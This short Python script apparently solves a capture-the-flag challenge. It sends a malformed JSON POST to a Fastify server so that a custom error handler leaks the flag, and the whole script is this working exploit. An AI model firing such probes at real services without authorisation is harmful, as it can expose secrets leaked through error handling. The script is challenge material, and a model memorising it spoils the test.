import sys, urllib.request, urllib.error
base = sys.argv[1].rstrip("/")
# malformed JSON body -> Fastify parser error -> setErrorHandler returns FLAG
req = urllib.request.Request(base + "/", data=b"{", method="POST", headers={"Content-Type": "application/json"})
try:
    print(urllib.request.urlopen(req).read().decode())
except urllib.error.HTTPError as e:
    print(e.code, e.read().decode())
